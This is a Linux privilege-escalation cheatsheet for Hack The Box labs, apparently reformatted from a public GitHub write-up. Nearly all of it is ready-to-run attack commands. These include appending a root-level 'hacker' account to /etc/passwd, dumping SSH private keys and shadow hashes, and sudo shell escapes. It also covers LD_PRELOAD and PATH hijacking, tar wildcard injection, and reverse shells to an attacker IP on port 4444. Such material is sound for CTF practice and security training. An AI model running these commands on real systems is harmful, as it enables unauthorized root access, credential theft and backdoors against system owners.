# Linux Privilege Escalation Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0D933C9FAB935EAF`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/privesc-linux.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/privesc-linux.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Linux Privilege Escalation Cheatsheet.

## Concept

Public hack the box write-up for Linux Privilege Escalation Cheatsheet.

## Objective

Reproduce the documented solution for Linux Privilege Escalation Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, python, file, tcpdump, hashcat, john, strace, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# 1. Sudo misconfiguration
sudo -l
# Check GTFOBins for any allowed binary

# 2. SUID binaries
find / -perm -4000 -type f 2>/dev/null
# Check GTFOBins for any unusual SUID binary

# 3. Writable /etc/passwd
ls -la /etc/passwd
# If writable, add a root user:
echo 'hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash' >> /etc/passwd

# 4. Readable /etc/shadow
ls -la /etc/shadow
# Copy hashes, crack with hashcat/john

# 5. SSH keys
cat /root/.ssh/id_rsa
cat /home/*/.ssh/id_rsa
find / -name "id_rsa" 2>/dev/null
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
# List sudo permissions
sudo -l

# Common GTFOBins exploits
sudo vim -c '!sh'
sudo find / -exec /bin/sh \;
sudo python3 -c 'import os; os.system("/bin/sh")'
sudo awk 'BEGIN {system("/bin/sh")}'
sudo less /etc/shadow  # then !sh
sudo man man  # then !sh
sudo env /bin/sh
sudo nmap --interactive  # nmap 
# #include 
# void _init() { unsetenv("LD_PRELOAD"); setuid(0); system("/bin/bash -p"); }
sudo LD_PRELOAD=/tmp/pe.so 

# LD_LIBRARY_PATH
# If: env_keep+=LD_LIBRARY_PATH
# Find shared libraries: ldd /usr/bin/program
# Create malicious .so replacing one of them
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Common SUID exploits (check GTFOBins)
# Custom SUID binary - check for:
# - Relative path calls (PATH hijacking)
# - Shared library injection
# - Command injection through arguments

# PATH hijacking
echo '/bin/bash -p' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
./vulnerable-suid-binary

# Shared library injection
# Use strace to find missing .so files
strace ./suid-binary 2>&1 | grep "No such file"
# Create malicious .so in writable location
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null

# Common capability exploits
# cap_setuid - python3
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_dac_read_search - tar
tar czf /tmp/shadow.tar.gz /etc/shadow
tar xzf /tmp/shadow.tar.gz

# cap_net_raw - tcpdump/python
# Sniff network traffic for credentials
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
# Check cron
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
ls -la /var/spool/cron/crontabs/

# Monitor with pspy
./pspy64

# Writable cron script
echo 'bash -i >& /dev/tcp/10.10.14.X/4444 0>&1' >> /path/to/cron-script.sh

# Wildcard injection (if cron runs: tar czf /tmp/backup.tar.gz *)
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > "--checkpoint=1"
echo 'bash -i >& /dev/tcp/10.10.14.X/4444 0>&1' > shell.sh
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
# Check kernel version
uname -r
cat /proc/version

# Search for exploits
searchsploit linux kernel 
# Or use linux-exploit-suggester

# Notable kernel exploits:
# DirtyPipe (CVE-2022-0847) - Linux 5.8+
# DirtyCow (CVE-2016-5195) - Linux 2.6.22 - 4.8.3
# PwnKit (CVE-2021-4034) - polkit pkexec
# Baron Samedit (CVE-2021-3156) - sudo < 1.9.5p2
# GameOver(lay) (CVE-2023-2640, CVE-2023-32629) - Ubuntu OverlayFS
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/privesc-linux.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/privesc-linux.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
